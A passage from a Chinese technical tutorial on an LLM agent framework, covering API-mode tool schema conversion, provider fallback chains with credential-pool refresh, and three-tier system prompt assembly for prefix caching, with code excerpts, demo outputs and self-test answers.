工具定义的形态差异。 出向转换还包含工具 schema：Chat Completions 包成 `{"type": "function", "function": {name, description, parameters}}`；Responses 是 `{"type": "function", "name", "parameters"}`；Anthropic 是 `{"name", "description", "input_schema"}`。同一份内部工具 schema（名字、描述、参数 JSON Schema）在三种模式下要套三种外壳；参数对象本身保持 JSON Schema 不变，这也是内部工具注册表只维护一份 schema 的原因。响应回来的工具调用同理：内部统一成 `{id, type: "function", function: {name, arguments}}`，arguments 一律序列化成字符串，回填时再解析。

模式识别失败的兜底与显式覆盖。 四级链路最末落到 `chat_completions`，是因为它是 OpenAI 兼容端点最广的协议形态：自建 vLLM、Ollama、DeepSeek、Google 兼容层等大多说这一套。显式参数优先级最高，是为了让用户在配置里能强制覆盖自动识别——比如某个兼容端点实际说 Responses 协议，自动识别会归到 chat_completions，显式指定即可纠正。真实工程还支持插件通过 `register_transport(api_mode, cls)` 注册自定义传输模式，`_resolve_api_mode` 遇到已注册模式同样视为显式，不会被静默改回 Chat Completions；这使得模式集合不止内置三种，而是可插拔的。

凭据与入口复用。 真实工程的运行期解析覆盖 API key、OAuth 令牌、自定义端点与凭据池；别名表把常见简称归一（`claude` → anthropic 系，`codex` → Responses 系），识别不到再用 base_url 主机名兜底。CLI 直连、Gateway 消息平台、ACP 编辑器接入、Cron 定时触发、子代理委派五条入口都在初始化阶段走同一条解析路径，保证同一配置在不同入口下落到同一 provider 与模式；mini 版 `resolve_runtime_provider` 保留“模式解析 + 凭据池 + 运行期对象”的装配骨架，OAuth 刷新、密钥链读取等真实能力留到第 9 章与凭据池对照。

为什么这样设计 / 代价是什么。 把内部消息格式固定成一种、转换只发生在进出边界，换来的是工具、记忆、压缩、轨迹等上层模块只面对一套结构，新增 provider 只需补一对 adapter；代价就是胶水成本：三种 wire 的角色映射、块合并、字段口径（用量、reasoning、finish_reason）都要逐条对齐，任何一种新协议都要同时维护 `to_wire` 与 `from_wire` 两条路径。模式解析的优先级链也有取舍：显式最优先保证用户配置不被覆盖，但 provider 名改写优先于 URL 启发式，意味着自定义端点若碰巧用了知名 provider 名，可能被误归到错误模式——真实源码用“URL 驱动放最后、provider 名先胜”的顺序在可预测性与兼容性之间折中。

### 四、动手验证

运行：

```
python demos\run_all.py --check demo_08_three_api_modes
```

或直接：

```
python demos\demo_08_three_api_modes.py
```

快照 `outputs/expected/demo_08_three_api_modes.txt` 关键输出：

```
- provider=openai-codex: {"api_mode": "codex_responses", "basis": "provider"}
- base_url=anthropic 官方: {"api_mode": "anthropic_messages", "basis": "base_url"}
- input 条数: 5
- function_call 项: {"arguments": "{\"expr\": \"1+1\"}", "call_id": "c1", "name": "calc", "type": "function_call"}
- tool_result 落在 user 消息: user
```

六种解析用例的 `basis` 依次为 `explicit / provider / provider / base_url / base_url / default`；三种响应还原后 `content` 均为“答案是 2”，reasoning 分别从各自结构里取到。

### 五、自测题与答案

1. 三种模式里 system 消息分别放在请求体的什么位置？

答案：`chat_completions` 留在 `messages` 数组首位；`codex_responses` 转成 `developer` 角色的 input item；`anthropic_messages` 抽离到独立的 `system` 字段（`to_wire` 的三个分支）。

2. `resolve_api_mode` 的四级优先级是什么？为什么 URL 启发式要放在最后？

答案：显式参数 → provider 名检测 → base_url 启发式 → 默认 Chat Completions。URL 判断放最后是为了让 provider 名改写优先；若按 URL 先判，配置指向自定义兼容端点的知名 provider 可能被误归到 Responses/Messages 协议（真实源码 #63425 的取舍）。

3. 工具结果在 Anthropic Messages 模式下为什么要合并进 user 消息？连续多条 tool 结果怎么处理？

答案：Anthropic 协议没有独立的 tool 角色，工具结果以 `tool_result` 块挂在 user 消息里；`to_wire` 检测到上一条已是带 `tool_result` 的 user 消息时，把新块 `extend` 进去，否则新开一条 user，避免出现连续 user 或孤立结果块。

4. 面试追问：内部只维护一种消息格式，相比每个 provider 各存一份结构，适配成本省在哪里？又额外付出什么？

答案：上层的工具执行、记忆注入、压缩、轨迹记录只实现一套；新增 provider 只需补 `to_wire`/`from_wire` 一对 adapter。额外代价是双向胶水要长期对齐角色映射、块结构、用量与 reasoning 字段口径，协议升级时两条路径都要跟；且内部格式必须能表达各家协议的公共子集，个别 provider 专有能力仍需在边界处特判。

## 第 9 章 回退链与凭据刷新

本章讲模型故障的运行期处置：主模型遇 429 限流、5xx 服务端错误按回退顺序切换；遇 401/403 鉴权失败先在凭据池轮换一把 key、同一 provider 重试一次，不行再切下一家；辅助任务（视觉、压缩、标题生成等）各有独立回退链；全部耗尽才抛出统一错误。对应案例 `demos/demo_09_fallback_refresh.py`，快照 `outputs/expected/demo_09_fallback_refresh.txt`，内核模块 `mini_hermes/provider.py`。

### 一、本章目标与前置

1. 目标 1：把错误分成限流（rate_limit）、服务端（server）、鉴权（auth）三类，说清每类的处置动作：切换 / 先刷新凭据再重试 / 切换。

2. 目标 2：读懂 `FallbackChain` 的 `attempts` / `switches` / `final_provider` / `active_index` 状态与留痕结构。

3. 目标 3：理解主对话链与辅助任务链相互独立的设计，以及回退链耗尽后的统一异常路径。

前置：第 8 章的 `RuntimeProvider` 与凭据池；需要读 `mini_hermes/provider.py` 的 `LLMError` 子类、`CredentialPool`、`FallbackChain`。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| 回退链（fallback chain） | 主 provider 失败后按顺序尝试的备用 provider 列表 | `FallbackChain.providers` |
| 错误分类（error class） | 按 HTTP 语义分为限流、服务端、鉴权三类，决定处置动作 | `RateLimitError/ServerError/AuthError` |
| 凭据刷新（credential refresh） | 401/403 时在凭据池轮换到下一把 active key | `CredentialPool.refresh` |
| 切换计数（switches） | 本次回退链里成功切到备用 provider 的次数 | `FallbackChain.switches` |
| 尝试记录（attempts） | 每次尝试的 provider、结果、凭据标签、错误信息，逐条留痕 | `FallbackChain.attempts` |
| 辅助回退链（auxiliary chain） | 视觉/压缩/标题/审批等辅助任务各自独立的 provider 链 | `auxiliary_fallback_recovery.py` |
| 链耗尽（chain exhausted） | 所有 provider 都失败后抛出的统一 `LLMError` | `complete` 末尾 |

### 三、真实源码逐段讲解

回退链的初始化与条目归一化。 真实工程在 `agent/agent_init_fallback.py` 把 legacy 单字典 `fallback_model` 与列表 `fallback_providers` 归一化成条目列表，记录 `_fallback_chain`、`_fallback_index`、`_fallback_activated`；初始化时还会同步凭据池条目标识，因为 OAuth 刷新可能在失败请求被恢复前就替换了令牌，单凭 key 值无法归因失败。

```
# ── hermes-agent/agent/agent_init_fallback.py（第 13–42 行，文件共 207 行）
def _fallback_entries(fallback_model) -> list[dict[str, Any]]:
    """Normalize legacy single-dict ``fallback_model`` / list ``fallback_providers``."""
    if isinstance(fallback_model, dict):
        fallback_model = [fallback_model]
    if not isinstance(fallback_model, list):
        return []
    return [
        f for f in fallback_model if isinstance(f, dict) and f.get("provider") and f.get("model")
    ]


def _init_fallback_chain(agent, fallback_model):
    # Stable pool-entry identity: OAuth refreshes can replace the token before a failed
    # request is recovered, so the key value alone can't attribute the failure.
    from agent.agent_runtime_helpers import sync_credential_pool_entry_id
    sync_credential_pool_entry_id(agent)

    # Ordered backups tried when the primary is exhausted (legacy single-dict or list).
    agent._fallback_chain = _fallback_entries(fallback_model)
    agent._fallback_index = 0
    agent._fallback_activated = getattr(agent, "_fallback_activated", False)
    # Legacy attribute kept for backward compat (tests, external callers)
    agent._fallback_model = agent._fallback_chain[0] if agent._fallback_chain else None
    chain = agent._fallback_chain
    if chain and not agent.quiet_mode:
        labels = [f"{f['model']} ({f['provider']})" for f in chain]
        if len(chain) == 1:
            print(f"🔄 Fallback model: {labels[0]}")
        else:
            print(f"🔄 Fallback chain ({len(chain)} providers): " + " → ".join(labels))
```

错误分类决定处置动作。 mini 版定义三类异常：`RateLimitError`（429/限流）、`ServerError`（5xx 服务端错误）、`AuthError`（401/403）。`FallbackChain.complete` 按 provider 顺序遍历：限流与服务端错误直接记录失败并 `break` 到下一个 provider；鉴权失败先问凭据池 `refresh()` 轮换，有可用新 key 就在同一 provider 再试一次（每个 provider 最多一次刷新重试），刷新不出新 key 才切走。成功后更新 `active_index`、累计 `switches`，并把本次尝试以 `{provider, outcome, credential, ...}` 记入 `attempts`。

```
# ── mini_hermes/provider.py（第 330–365 行，文件共 365 行）
    def __init__(self, primary: RuntimeProvider, fallbacks: list[RuntimeProvider] | None = None):
        self.providers = [primary] + list(fallbacks or [])
        self.attempts: list[dict[str, Any]] = []
        self.switches = 0
        self.active_index = 0

    @property
    def final_provider(self) -> str:
        return self.providers[self.active_index].name

    def complete(self, messages: list[dict[str, Any]], tools: list[dict[str, Any]] | None = None) -> LLMResponse:
        idx = self.active_index
        while idx < len(self.providers):
            prov = self.providers[idx]
            for attempt in range(2):  # 每个 provider 最多一次“刷新凭据后重试”
                try:
                    resp = prov.complete(messages, tools)
                    if idx != self.active_index:
                        self.switches += 1
                        self.active_index = idx
                    self.attempts.append({"provider": prov.name, "outcome": "ok", "credential": prov.credential_label()})
                    return resp
                except AuthError as exc:
                    refreshed = prov.pool.refresh() if prov.pool else None
                    self.attempts.append({
                        "provider": prov.name, "outcome": "auth", "credential": prov.credential_label(),
                        "refreshed": refreshed is not None, "error": str(exc) or "auth",
                    })
                    if refreshed is None:
                        break  # 无可用凭据 → 切换下一个 provider
                    continue  # 刷新成功 → 同一 provider 再试一次
                except (RateLimitError, ServerError) as exc:
                    self.attempts.append({"provider": prov.name, "outcome": exc.kind, "error": str(exc) or exc.kind})
                    break
            idx += 1
        raise LLMError("所有 provider 都失败：回退链耗尽")
```

401/403 与 429/5xx 的处置差别是设计重点。 鉴权失败往往是单把 key 过期或被限流，换一把同 provider 的 key 就能恢复，直接切走会白白丢掉一个可用 provider；而限流/服务端错误是 provider 侧容量问题，换 key 通常无效，应直接切备用。凭据池 `refresh` 把当前 key 标记 `expired`，轮询下一个 `active` 条目，返回新凭据标签；demo 第 2 段两把 key，第一次 401 刷新到 `auth#2` 后第二次成功，`attempts` 第一条带 `refreshed: true`，当前凭据标签为 `auth#2`。

成功后沿原对话继续。 切换 provider 不需要重问用户：`attempts` 留痕之外，请求携带的仍是同一份内部消息历史，新 provider 从 `messages` 继续；`final_provider` 记录最终实际应答的 provider，便于在用量账单与排障里区分主用/备用。demo 第 1 段主模型 429，切到备用 provider 成功，`switches == 1`，`final_provider == fallback`。

辅助任务独立回退链。 真实工程里主对话、视觉分析、上下文压缩、标题生成、审批分类、review 子代理等辅助任务各有自己的 provider 与回退配置；辅助路径还有独立的参数修复阶梯（parameter rungs）：备用模型拒绝 `temperature`、`max_tokens` 或 reasoning 字段时，逐条剥掉不兼容参数重试，而不是整条任务直接失败。

```
# ── hermes-agent/agent/auxiliary_fallback_recovery.py（第 1–8 行，文件共 61 行）
"""Parameter-rejection recovery for auxiliary fallback candidates.

The primary auxiliary request runs the full recovery ladder in ``auxiliary_client``; a fallback
candidate (per-task chain, main fallback chain, discovery) used to get a single shot, so a fallback
model that rejects ``temperature``, ``max_tokens`` or a reasoning field failed the whole task even
though the same parameter rungs would have recovered it on the primary path (#78273, #72351).
This module runs those rungs — and only those — around a candidate's request.
"""
```

耗尽路径。 所有 provider 都失败后，`FallbackChain` 抛出统一 `LLMError("所有 provider 都失败：回退链耗尽")`；`attempts` 保留全程记录（含每条失败的 outcome 与错误信息），上层据此给用户紧凑的失败提示，并决定是否落一条错误 assistant 消息。demo 第 3 段主模型 503、备用 429，两次尝试后抛 `LLMError`，尝试次数为 2。

错误分类的来源。 真实工程的错误分类在 `agent/error_classifier.py` 一带按 HTTP 状态码与 SDK 异常类型归类：429 与限流响应头归 rate_limit，5xx 与网络/服务端不可用归 server，401/403 与令牌失效归 auth；分类结果决定走重试、刷新还是切换。mini 版用三个异常子类直接表达这一分类，脚本化模型可以注入 `{"raise": "rate_limit" | "server" | "auth"}` 复现每一条路径。分类口径必须在客户端统一：同一 provider 不同 SDK 可能把限流包成不同异常类型，若分类错位，就会出现“该切备用时在反复刷 key、该刷 key 时直接放弃”的错误处置。

链状态字段的含义。 `FallbackChain` 的四个状态字段各有用途：`providers` 是主备顺序列表；`active_index` 指向当前实际在用的 provider 下标；`switches` 记录本次会话累计成功切换次数；`attempts` 是逐条尝试账本，每条含 provider 名、outcome（`ok`/`rate_limit`/`server`/`auth`）、凭据标签、刷新标记与错误信息。`final_provider` 是只读属性，返回 `providers[active_index].name`。观测时区分“试过几家”和“切成功几次”：`attempts` 长度是尝试次数，`switches` 是成功切换次数，二者不能混用；主模型自身失败重试一次仍记在主 provider 名下，不计数为切换。

刷新重试的边界。 每个 provider 最多做一次“刷新凭据后重试”：`AuthError` 分支先 `pool.refresh()`，拿到新凭据就 `continue` 回到同一 provider 的尝试循环；池里所有条目都 `expired` 时 `refresh()` 返回 `None`，直接切下一家。这个“一次刷新”的上限是刻意的：反复在同一把失效凭据上重试只会拖长故障时间；真实工程还配合凭据冷却（cooldown）与健康标记，故障 provider 一段时间内不再优先选中。`RateLimitError` 与 `ServerError` 不碰凭据，记录后立即 `break` 到下一个 provider，避免把限流误判成鉴权问题。

主对话链与辅助链的配置位置。 真实工程配置里主模型与 `fallback_providers` 组成主对话链；压缩、审批分类、标题生成、review、MCP 等辅助任务各自有 provider/model/base_url/api_key/api_mode 配置块（`hermes_cli/config_defaults.py:744` 一带），辅助链解析时复用同一套 provider 客户端构造与凭据来源。辅助链的参数修复阶梯独立于主链：备用模型拒绝某字段时，逐条剥掉 `temperature`、`max_tokens`、reasoning 等不兼容参数重试，而不是把整条任务判死；这也是为什么辅助任务能接能力较弱的小模型而不必追求协议完全对齐。

为什么这样设计 / 代价是什么。 回退链把 provider 故障从“本轮直接失败”降级为“换一家再试”，显著提升长驻 agent 的可用性；代价是引入了延迟不确定性：一次失败请求要先走完当前 provider 的重试/刷新，才切到下一家，尾延迟被拉长；且不同 provider 的协议、上下文窗口、工具支持不一致，切换后可能出现行为差异（如某家不接受 reasoning 字段）。凭据刷新把“单 key 故障”隔离在 provider 内部，但凭据池自身要维护过期/活跃状态与冷却，轮换策略不当会在多把 key 间抖动。辅助链独立则避免压缩/标题等轻任务占用主对话额度，代价是每套链都要单独配置 provider 与凭据，运维面变大。

### 四、动手验证

运行：

```
python demos\run_all.py --check demo_09_fallback_refresh
```

或直接：

```
python demos\demo_09_fallback_refresh.py
```

快照 `outputs/expected/demo_09_fallback_refresh.txt` 关键输出：

```
- 最终 provider: fallback
- 切换次数: 1
- 尝试记录: [{"error": "429 限流", "outcome": "rate_limit", "provider": "primary"}, {"credential": "fallback#1", "outcome": "ok", "provider": "fallback"}]
- 当前凭据标签: auth#2
- 捕获异常: LLMError: 所有 provider 都失败：回退链耗尽
```

第 2 段鉴权失败先刷新同 provider 重试，`attempts` 第一条 `outcome: "auth"`、`refreshed: true`，第二条 `outcome: "ok"`；第 3 段两次失败后链耗尽，尝试记录含 `server` 与 `rate_limit` 两条。

### 五、自测题与答案

1. 为什么 401/403 先刷新凭据重试，而 429/5xx 直接切下一个 provider？

答案：鉴权失败常是单把 key 过期，同 provider 换 key 可恢复；限流/服务端错误是 provider 侧容量问题，换 key 无效。因此 `AuthError` 走池内刷新一次重试，`RateLimitError/ServerError` 直接记录并切换（`provider.py` 的 `FallbackChain.complete` 两个 except 分支）。

2. `attempts` 记录里为什么要带凭据标签？只记 provider 名不够吗？

答案：同一 provider 凭据池可能有多把 key 轮换，失败归因要定位到具体凭据条目；OAuth 刷新还可能在恢复前替换令牌，单看 key 值会误判。真实工程在初始化时同步凭据池条目标识，mini 版以 `credential` 标签（如 `auth#2`）留痕。

3. 辅助任务（压缩、标题、视觉）为什么不用主对话的回退链？

答案：辅助任务通常可选更快更便宜的小模型，参数与额度要求不同；独立链允许各自配置 provider、模型与备用顺序，参数不兼容时走独立修复阶梯剥字段重试，避免轻任务占用主对话额度或被主链协议限制卡住。

4. 面试追问：回退链提升了可用性，但尾延迟和行为一致性上有什么代价？生产环境要注意什么？

答案：失败请求要先走完当前 provider 重试/刷新才切换，尾延迟不可控；不同 provider 上下文窗口、工具与参数支持不一致，切换后行为可能漂移。生产上应给每段尝试设超时与次数上限，按错误类型区分重试策略，记录 `attempts` 便于归因，并对备用模型做工具/协议能力校验，避免切到不兼容的端点。

## 第 10 章 Prompt 三层组装与稳定性

本章讲 system prompt 的分层结构：`stable`（身份、个性、工具指引、技能索引）→ `context`（AGENTS.md / `.hermes.md` 等项目上下文文件）→ `volatile`（记忆快照、用户画像、日期行）；会话开始时冻结快照，中途写记忆不影响本轮；临时通知层只在请求时拼接；缓存断点只打在稳定前缀上。对应案例 `demos/demo_10_prompt_tiers.py`，快照 `outputs/expected/demo_10_prompt_tiers.txt`，内核模块 `mini_hermes/prompt.py`、`mini_hermes/persona.py`。

### 一、本章目标与前置

1. 目标 1：说清三层各自装什么内容、谁会写、何时变、是否会打破上游前缀缓存。

2. 目标 2：理解 `FrozenPrompt` 的冻结语义：会话中途改写 `MEMORY.md` 不改变本轮 prompt，下一会话才生效；压缩重建时 stable 层字节不变、volatile 重取快照。

3. 目标 3：认识 `CachePlan` 为 Anthropic 打缓存断点的位置，以及 volatile 通知层为什么不打断点、不回写 system prompt。

前置：第 6 章生命周期里的冻结 prompt 步骤；需要读 `mini_hermes/prompt.py` 的 `PromptTiers`、`PromptBuilder`、`FrozenPrompt`、`VolatileLayer`，以及 `mini_hermes/persona.py` 的文件边界表。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| stable 层 | 会话期字节稳定的身份、个性、工具指引、技能索引，打缓存断点 | `PromptTiers.stable` |
| context 层 | 项目上下文文件（AGENTS.md、`.hermes.md` 等），随提交变化 | `PromptTiers.context` |
| volatile 层 | 记忆快照、用户画像、日期行，每会话开始取一次快照 | `PromptTiers.volatile` |
| 冻结快照（frozen snapshot） | 会话开始时把记忆/画像文本固化进 prompt，中途不再回读 | `FrozenPrompt.from_sources` |
| 上下文文件（context files） | 从 cwd 向上到 git 根收集的 AGENTS.md / `.hermes.md` | `load_context_files` |
| 临时通知层（volatile notices） | 预算/压力/召回通知，贴本轮最后一条 user，不落库 | `VolatileLayer` |
| 缓存断点（cache breakpoint） | `cache_control` 标记位置，告诉上游前缀缓存可复用到哪里 | `CachePlan.mark_system` |

### 三、真实源码逐段讲解

三层划分写在真实文件头注释里。 `agent/system_prompt.py` 文件头明确：system prompt 每会话构建一次、跨轮复用，只有上下文压缩才触发重建，以保住上游前缀缓存；三层用 `\n\n` 拼接——`stable` 是身份、指引、环境提示、编码简报、平台提示；`context` 是工作区快照、调用方 system_message、上下文文件；`volatile` 是技能索引、记忆、USER.md、外部记忆、时间戳行。

```
# ── hermes-agent/agent/system_prompt.py（第 1–9 行，文件共 1040 行）
"""System-prompt assembly for :class:`AIAgent`.

Built once per session and reused across turns (only context compression
triggers a rebuild) so the upstream prefix cache stays warm.  Three tiers are
joined with ``\\n\\n``: ``stable`` (identity, guidance, env hints, coding brief,
platform hints), ``context`` (workspace snapshot, caller ``system_message``,
context files) and ``volatile`` (skills index, memory, USER.md, external memory
provider, timestamp line).  See ``references/system-prompt-invariant.md``.
"""
```

各层装配顺序。 `build_system_prompt_parts`（`agent/system_prompt.py:850`）先装 stable：身份与 SOUL、技能指引、编码姿态；再装 context：调用方消息、项目上下文文件、工作区快照；最后装 volatile：技能索引、记忆、画像、外部记忆块、时间戳。工作树相关块排在项目上下文之后，让共享上下文文件能留在跨工作树的最长公共前缀里。

```
# ── hermes-agent/agent/system_prompt.py（第 850–876 行，文件共 1040 行）
def build_system_prompt_parts(agent: Any, system_message: Optional[str] = None) -> dict[str, str]:
    """Assemble the system prompt as three ordered cache tiers: ``stable`` (identity,
    guidance and the coding brief), ``context`` (caller ``system_message``, project
    context files, workspace snapshot and remaining workspace guidance) and
    ``volatile`` (skills index, memory, user profile, external memory block,
    timestamp line, runtime environment hints).  Worktree-dependent blocks follow project context so a
    shared context file can remain in the longest common prefix across worktrees.
    Never re-rendered mid-session."""
    # Model context window scales the context-file caps; stable per conversation.
    _cc_len = getattr(getattr(agent, "context_compressor", None), "context_length", None)
    _ctx_len = _cc_len if isinstance(_cc_len, int) and _cc_len > 0 else None
    # ── Stable tier ────────────────────────────────────────────────
    stable_parts, _soul_loaded = _identity_parts(agent, _ctx_len)
    # The skill_view() pointer dangles without skill tools OR without the
    # hermes-agent skill installed, so the variant is chosen after the skills
    # index is built; this slot holds its position.
    _help_guidance_slot = len(stable_parts)
    stable_parts.append(HERMES_AGENT_HELP_GUIDANCE_NO_SKILLS)
    stable_parts.extend(_guidance_parts(agent))
    skills_prompt = _skills_prompt(agent)
    # Skill-pointer variant requires BOTH skill_view AND the hermes-agent skill
    # in the rendered index (pure string check — inherits the index's stability).
    if "skill_view" in (agent.valid_tool_names or set()) and "- hermes-agent:" in skills_prompt:
        stable_parts[_help_guidance_slot] = HERMES_AGENT_HELP_GUIDANCE
    stable_parts.extend(_alibaba_identity_part(agent))
    # Pinned skills are per-agent constants (resolved once), so they live in the stable prefix.
    stable_parts.extend(_auto_load_parts(agent))
```

mini 内核的分层构建。 `PromptBuilder.build` 把各路来源归位：身份、SOUL.md、工具指引、技能索引进 stable；上下文文件按 `# 文件名` 节进 context；记忆快照、USER.md、日期行进 volatile；空节不渲染。`section_names()` 只返回每层各节首行签名，便于断言层内成员而不被全文淹没。

```
# ── mini_hermes/prompt.py（第 36–63 行，文件共 161 行）
    @staticmethod
    def build(
        *,
        identity: str = "You are Hermes, a general-purpose agent.",
        soul: str = "",
        tool_guidance: str = "",
        skills_index: str = "",
        context_files: list[tuple[str, str]] | None = None,
        memory_snapshot: str = "",
        user_profile: str = "",
        date_line: str = "",
    ) -> PromptTiers:
        stable: list[str] = [identity]
        if soul:
            stable.append(f"# SOUL.md\n{soul}")
        if tool_guidance:
            stable.append(f"# Tool guidance\n{tool_guidance}")
        if skills_index:
            stable.append(f"# Skills index\n{skills_index}")
        context = [f"# {name}\n{body}" for name, body in (context_files or []) if body]
        volatile: list[str] = []
        if memory_snapshot:
            volatile.append(f"# MEMORY.md\n{memory_snapshot}")
        if user_profile:
            volatile.append(f"# USER.md\n{user_profile}")
        if date_line:
            volatile.append(f"# Date\n{date_line}")
        return PromptTiers(stable=stable, context=context, volatile=volatile)
```

冻结快照：会话内不改写本轮 prompt。 `FrozenPrompt.from_sources` 在会话开始时从记忆仓库取 `MEMORY.md`/`USER.md` 快照拼进 volatile，之后 `self._text` 固定。这解释了一个关键冲突：agent 自己在会话中途用 memory 工具改写了记忆文件，本轮 prompt 不会、也不应该跟着变——否则同一轮内 system prompt 前后不一致，且 stable/前缀缓存被打乱。新记忆要下一个会话才进入冻结快照；压缩边界重建时（`rebuild_after_compaction`），stable/context 深拷贝保持字节不变，只把 volatile 里的记忆/画像节替换成最新快照。

```
# ── mini_hermes/prompt.py（第 78–103 行，文件共 161 行）
    @classmethod
    def from_sources(cls, *, memory_store=None, **kwargs) -> "FrozenPrompt":
        if memory_store is not None:
            kwargs.setdefault("memory_snapshot", memory_store.render_target("memory"))
            kwargs.setdefault("user_profile", memory_store.render_target("user"))
        return cls(PromptBuilder.build(**kwargs))

    @property
    def text(self) -> str:
        return self._text

    def rebuild_after_compaction(self, memory_store=None) -> "FrozenPrompt":
        """压缩后重建：stable/context 逐字节不变；volatile 重新取快照（真实工程在压缩边界重取）。"""
        tiers = copy.deepcopy(self.tiers)
        if memory_store is not None:
            tiers.volatile = [p for p in tiers.volatile if not p.startswith(("# MEMORY.md", "# USER.md"))]
            mem = memory_store.render_target("memory")
            usr = memory_store.render_target("user")
            if mem:
                tiers.volatile.insert(0, f"# MEMORY.md\n{mem}")
            if usr:
                tiers.volatile.insert(1, f"# USER.md\n{usr}")
        self.tiers = tiers
        self._text = tiers.render()
        self.build_count += 1
        return self
```

五份“会变的文件”的边界。 `persona.py` 的 `FILE_BOUNDARIES` 表把文件归属讲清：`SOUL.md` 用户手写、很少变、进 stable；`AGENTS.md` 仓库维护、随提交变、进 context；`.hermes.md` 是项目级 Hermes 专属规则，优先于同名 AGENTS.md；`MEMORY.md`/`USER.md` 由 agent 自己运行时写、有字符上限（mini 分别 2200/1375），以会话快照形式进 volatile，写完下个会话生效。`load_context_files` 从 cwd 向上走到 git 根，外层目录在前、内层更具体；`.hermes.md` 存在时替代同目录 AGENTS.md。

临时层与缓存断点。 `VolatileLayer.notices` 只在 `applied` 时拼到本轮最后一条 user 消息，原始消息与 system prompt 都不改写；无通知时原样返回。`CachePlan.mark_system` 把三层 system 文本变成带 `cache_control` 的 blocks：stable 尾、context 尾各打一个断点，volatile 尾不打——它每会话才变一次，打断点收益低；`mark_messages` 在最后一条非 system 消息打移动断点，随对话推进，老断点保留在稳定前缀上。真实工程 `agent/prompt_caching.py:18` 的 `PromptCachePlan` 是请求本地的消息/工具断点计划，默认布局是静态 system 前缀、system 尾、最后两条非 system 消息四个断点，共享同一 TTL（5m 或 1h）。

Persona 装配与上下文文件收集。 `PersonaBundle.apply` 把 SOUL 节插入 stable 第二位（身份之后），把上下文文件节追加到 context 层，插入前先去重，避免同一文件被重复拼装。`load_context_files` 从当前 cwd 向上走到 git 根，目录链外层在前、内层更具体：同名上下文文件就近覆盖；`.hermes.md` 存在时优先于同目录 AGENTS.md。文件读取有字符上限（mini 4000 字符），超长截断，防止单个巨型上下文文件挤占整个 volatile 之前的前缀空间。真实工程 `prompt_builder.py` 还会把工作区快照、平台提示、编码简报按归属分到不同层，`system_prompt.py` 负责最终拼接与层序保证。

冻结与重建的字节一致性要求。 前缀缓存按字节匹配前缀，因此 stable 层不仅内容要稳，顺序与分隔符也不能变：`PromptTiers.render` 固定按 stable → context → volatile 顺序、层内按构造顺序、用 `\n\n` 连接；`rebuild_after_compaction` 深拷贝旧 tiers，只替换 volatile 里的记忆/画像节，stable 与 context 原样保留。只要 stable 字节一致，压缩后下一轮请求仍能命中上游缓存的 stable 前缀；若重建时改动了身份或指引文案，该前缀缓存一次性击穿，这属于有意的显式更新，不是静默损耗。

临时通知层与正式记忆的边界。 预算警告、上下文压力、外部记忆召回都走 `VolatileLayer`：拼到本轮最后一条 user 消息的 `<system-notice>` 里，请求结束即丢弃，既不回写冻结 prompt，也不进会话历史，更不会被记忆工具当成可沉淀的事实。正式跨会话偏好只走 MEMORY.md/USER.md 快照通道；两条通道混用会让临时警告污染长期记忆，也会让 stable 前缀失去稳定性。demo 第 5 段断言原始 user 消息未被改写、system 消息不动、无通知时原样返回，验证的就是这条边界。

为什么这样设计 / 代价是什么。 三层划分的核心目的是前缀缓存稳定：把“几乎不变”的身份指引放 stable，把“随项目变”的上下文放 context，把“每会话变”的记忆/时间放 volatile，上游就能复用最长稳定前缀，显著降低重复输入 token 成本。代价是冻结语义带来延迟一致性：会话中途学到的新偏好本轮不生效，用户可能感知“刚说的没记住”；压缩重建只能刷新 volatile，stable 若要更新必须接受一次前缀缓存击穿。上下文文件进 context 层也意味着它们变化时该层之后的缓存前缀作废，因此工程把工作树相关块排在共享上下文之后，尽量拉长公共前缀。

### 四、动手验证

运行：

```
python demos\run_all.py --check demo_10_prompt_tiers
```

或直接：

```
python demos\demo_10_prompt_tiers.py
```

快照 `outputs/expected/demo_10_prompt_tiers.txt` 关键输出：

```
- stable 节数: 4
- context 节数: 2
- volatile 节数: 3
- 写盘后旧文本仍不含新记忆: True
- stable 字节一致: True
- volatile 已含新记忆: True
```

第 3 段断言记忆快照落在 volatile、不在 stable；第 4 段会话中途 `store.add` 后旧 `frozen.text` 仍不含新记忆，`rebuild_after_compaction` 后 stable 字节一致、volatile 已含新记忆；第 5 段临时通知只贴到最后一条 user，原始 user 与 system 消息均未被改写。

### 五、自测题与答案

1. stable / context / volatile 三层分别装什么？哪层变化会打掉上游前缀缓存？

答案：stable 装身份、SOUL、工具指引、技能索引；context 装 AGENTS.md/`.hermes.md` 等项目上下文文件；volatile 装记忆快照、画像、日期行。stable 会话期字节不变；context 变化会使该层之后的前缀作废；volatile 每会话重建，不打缓存断点。

2. 会话中途 agent 写了 MEMORY.md，为什么本轮 prompt 看不到这条记忆？什么时候才生效？

答案：prompt 在会话开始时冻结成快照，中途不回读记忆文件；新写入下一个会话构建 `FrozenPrompt` 时才进 volatile 层。压缩边界的 `rebuild_after_compaction` 也只刷新 volatile，stable 保持字节不变（`prompt.py` 的 `FrozenPrompt`）。

3. 为什么缓存断点不打在 volatile 层尾部？

答案：volatile 每会话才变一次，且记忆/日期内容波动大，打断点收益低；断点优先打在稳定的 stable 尾、context 尾和最后一条非 system 消息，让可复用前缀尽量长（`prompt_caching.py` 的 `PromptCachePlan` 布局）。

4. 面试追问：冻结快照保证了本轮 prompt 一致性，但“刚说的偏好下轮才生效”是个什么取舍？生产上怎么缓解？

答案：冻结换前缀缓存稳定与本轮一致性，代价是记忆更新有一轮延迟。缓解方式：高优先级偏好可通过临时通知层或本轮显式召回注入当前请求；跨会话的持久偏好才走 MEMORY.md 快照；压缩重建时刷新 volatile，保证长会话内新记忆不至于拖延太久。设计上要明确区分“本轮临时上下文”与“跨会话长期记忆”两条通道。

## 第 11 章 上下文压缩与缓存

本章讲长会话的上下文治理：预检阈值 50%、轮间卫生压缩 85%；压缩前先刷记忆；中间轮次有损摘要、保留尾部 N 条、工具调用与结果成对不拆；压缩产生子会话保留血缘；摘要失败走 fallback 摘要器；缓存断点落在稳定前缀。对应案例 `demos/demo_11_compress_cache.py`，快照 `outputs/expected/demo_11_compress_cache.txt`，内核模块 `mini_hermes/compaction.py`、`mini_hermes/prompt.py`。

### 一、本章目标与前置

1. 目标 1：区分预检压缩（preflight 50%）与卫生压缩（hygiene 85%）两个触发点，理解压力估算口径。

2. 目标 2：掌握压缩切点规则：保留最后 N 条、工具对整体划入保留侧、摘要与首条 user 合并不产生连续 user。

